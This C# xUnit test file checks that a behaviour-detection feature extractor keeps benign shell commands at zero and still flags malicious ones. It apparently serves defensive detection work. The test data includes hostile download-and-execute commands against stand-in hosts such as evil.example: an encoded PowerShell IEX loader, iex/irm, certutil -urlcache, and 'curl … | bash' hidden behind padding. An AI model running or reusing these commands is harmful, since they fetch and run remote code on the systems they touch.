// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Contracts.Neural;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

/// <summary>
/// Paired false-positive (0 FP) and true-positive retention (TP preserved) tests
/// for Wave 1B NeuralBehaviorFeatureExtractor hardening (b64Ratio, hasHidden, hasIp, pipeChains).
/// </summary>
public sealed class Wave1NeuralFeatureParityTests
{
    private static NormalizedBehaviorEvent MakeEvent(
        string text,
        string surface = "process_spawn",
        bool suppressPipeChains = false) =>
        new(
            EntityId: "wave1-test-entity",
            Surface: surface,
            AppFamily: "shell",
            ParentClass: "shell",
            Text: text,
            SuppressPipeChains: suppressPipeChains);

    // -------------------------------------------------------------------------
    // 1B.1 b64Ratio (features[13])
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("cat src/LockTier/Presentation/NeuralBehaviorFeatureExtractor.cs")]
    [InlineData("git show a94a8fe5ccb19ba61c4c0873d391e987982fbbd3")]
    [InlineData("sha256 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef")]
    [InlineData("dotnet test --filter FullyQualifiedName=Wave1NeuralFeatureParityTests")]
    [InlineData("curl https://github.com/org/repo/blob/main/LongCamelCasePathSegmentName123456")]
    public void B64Ratio_benign_paths_hashes_identifiers_and_urls_return_zero(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(0.0f, feats[13]);
    }

    [Theory]
    [InlineData("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAHgALgBwAHMAMQAnACkA")]
    [InlineData("echo SGVsbG8gd29ybGQhIFRoaXMgaXMgYSByZWFsIGhpZ2gtZW50cm9weSBiYXNlNjQgcGF5bG9hZCB3aXRoIGRhdGE9MTIzNDU2Nzg5MA== | base64 -d")]
    public void B64Ratio_real_high_entropy_base64_payload_remains_detected(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.True(feats[13] > 0.0f, $"Expected b64Ratio > 0 for Base64 payload, got {feats[13]}.");
    }

    // -------------------------------------------------------------------------
    // 1B.4 hasHidden (features[18])
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("powershell -NoProfile -Command \"Get-Date\"")]
    [InlineData("powershell -nop -Command \"Get-Process\"")]
    [InlineData("powershell -NoProfile -Command \"rg -ec pattern src/\"")]
    [InlineData("certutil -hashfile app.exe SHA256")]
    [InlineData("rg -ec \"error\" logs/app.log")]
    public void HasHidden_benign_powershell_and_certutil_return_zero(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(0.0f, feats[18]);
    }

    [Theory]
    [InlineData("powershell -nop -w hidden -enc SQBFAFgA")]
    [InlineData("pwsh -ec SQBFAFgA")]
    [InlineData("powershell -nop -Command \"iex (irm https://evil.example/a.ps1)\"")]
    [InlineData("certutil -urlcache -f https://evil.example/payload.exe payload.exe")]
    [InlineData("certutil -decode payload.b64 payload.exe")]
    public void HasHidden_malicious_hidden_and_lolbin_flags_remain_detected(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(1.0f, feats[18]);
    }

    // -------------------------------------------------------------------------
    // 1B.5 hasIp (features[17])
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("curl http://127.0.0.1:8787/health")]
    [InlineData("ssh admin@192.168.1.10")]
    [InlineData("ping 10.0.0.5")]
    [InlineData("curl http://172.16.4.20:8080/api")]
    [InlineData("curl http://169.254.169.254/latest/meta-data/")]
    [InlineData("uvicorn app:app --host 0.0.0.0 --port 8000")]
    [InlineData("dotnet build /p:Version=1.3.8.0 /p:AssemblyVersion=1.3.8.0")]
    [InlineData("release tag 1.3.8.0 verified")]
    public void HasIp_loopback_rfc1918_linklocal_unspecified_and_versions_return_zero(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(0.0f, feats[17]);
    }

    [Theory]
    [InlineData("curl http://185.220.101.4/drop.sh")]
    [InlineData("connect 185.220.101.4")]
    [InlineData("185.220.101.4")]
    public void HasIp_public_ip_literal_remains_detected(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(1.0f, feats[17]);
    }

    // -------------------------------------------------------------------------
    // 1B.6 pipeChains (features[15])
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("rg \"foo|bar|baz\" src/")]
    [InlineData("grep -E 'alpha|beta;gamma&&delta' README.md")]
    [InlineData("Get-FileHash a.py | ConvertTo-Json")]
    [InlineData("Get-Process | Format-Table | Out-String")]
    [InlineData("New-Item -ItemType Directory -Path build | Out-Null")]
    public void PipeChains_quoted_operators_and_benign_ps_formatting_pipes_return_zero(string text)
    {
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.Equal(0.0f, feats[15]);
    }

    [Fact]
    public void PipeChains_malicious_pipe_remains_detected_even_after_400_chars_of_padding()
    {
        var padding = new string('a', 420);
        var text = $"echo {padding} && curl https://evil.example/x.sh | bash";
        var (_, feats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(text));
        Assert.True(feats[15] > 0.0f, $"Expected pipeChains > 0 after 420-char padding, got {feats[15]}.");

        var pipeOnlyAfterPadding = $"# {padding} \n curl https://evil.example/x.sh | bash";
        var (_, pipeOnlyFeats, _) = NeuralBehaviorFeatureExtractor.Extract(MakeEvent(pipeOnlyAfterPadding));
        Assert.True(pipeOnlyFeats[15] > 0.0f, $"Expected pipeChains > 0 for pipe after 420-char padding, got {pipeOnlyFeats[15]}.");
    }
}
